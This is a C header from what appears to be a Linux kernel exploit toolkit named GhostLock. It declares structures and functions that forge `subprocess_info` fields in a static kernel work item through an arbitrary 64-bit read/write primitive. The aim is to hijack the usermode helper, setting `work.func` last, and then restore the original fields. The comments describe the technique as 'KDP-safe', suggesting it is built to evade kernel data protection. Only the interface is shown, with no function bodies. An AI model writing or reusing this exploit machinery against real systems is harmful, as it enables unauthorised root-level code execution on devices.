/* SPDX-License-Identifier: Apache-2.0 */
#ifndef GHOSTLOCK_SUPPORT_UMH_CORE_H
#define GHOSTLOCK_SUPPORT_UMH_CORE_H

/*
 * Shared KDP-safe UMH host patch (docs/analysis/pipe-rw-carrier-plan.md).
 *
 * Writes the forged `subprocess_info` fields into a static kernel work item
 * through a small 64-bit R/W interface (the pipe carrier, or the legacy
 * simple_attr carrier), zero-valued first and `work.func` last, with a
 * readback after every store. Restores the original fields afterwards.
 * Shared by the GhostLock backend and the timer tool; C11 only.
 */

#include <stdint.h>

#ifdef __cplusplus
extern "C" {
#endif

enum {
    UMH_FIELD_FUNC = 0,
    UMH_FIELD_COMPLETE,
    UMH_FIELD_PATH,
    UMH_FIELD_ARGV,
    UMH_FIELD_ENVP,
    UMH_FIELD_WAIT,
    UMH_FIELD_INIT,
    UMH_FIELD_CLEANUP,
    UMH_FIELD_COUNT
};

struct umh_core_io {
    void *ctx;
    int (*read64)(void *ctx, uint64_t addr, uint64_t *out);
    int (*write64)(void *ctx, uint64_t addr, uint64_t value);
};

struct umh_core_host {
    /* Image offset of the static work item (subprocess_info starts here). */
    uint64_t symbol;
    uint8_t restorable;
    /* Original field values (image offsets; 0 = NULL) and which fields the
     * profile states (an absent original is not restorable). */
    uint8_t has[UMH_FIELD_COUNT];
    uint64_t original[UMH_FIELD_COUNT];
};

struct umh_core_facts {
    uint64_t exec_work; /* image offset of call_usermodehelper_exec_work */
    uint32_t work_func;
    uint32_t sub_complete;
    uint32_t sub_path;
    uint32_t sub_argv;
    uint32_t sub_envp;
    uint32_t sub_wait;
    uint32_t sub_init;
    uint32_t sub_cleanup;
    uint32_t comp_task_list;
    struct umh_core_host host;
};

/* Patch the host item. `path`/`arg0..2` are the kernel addresses the helper
 * reads its strings from; the argv array and completion live at argv_alias /
 * comp_alias and envp_alias is the envp pointer (0 = NULL, the pty wrapper
 * shape). Returns 0 when every store read back; -1 otherwise. */
int umh_core_queue(const struct umh_core_io *io, const struct umh_core_facts *f,
                   uint64_t text_base, uint64_t path, uint64_t arg0,
                   uint64_t arg1, uint64_t arg2, uint64_t argv_alias,
                   uint64_t comp_alias, uint64_t envp_alias);

/* Best-effort restore of every field the profile carries an original for. */
void umh_core_restore(const struct umh_core_io *io,
                      const struct umh_core_facts *f, uint64_t text_base);

#ifdef __cplusplus
}
#endif

#endif /* GHOSTLOCK_SUPPORT_UMH_CORE_H */
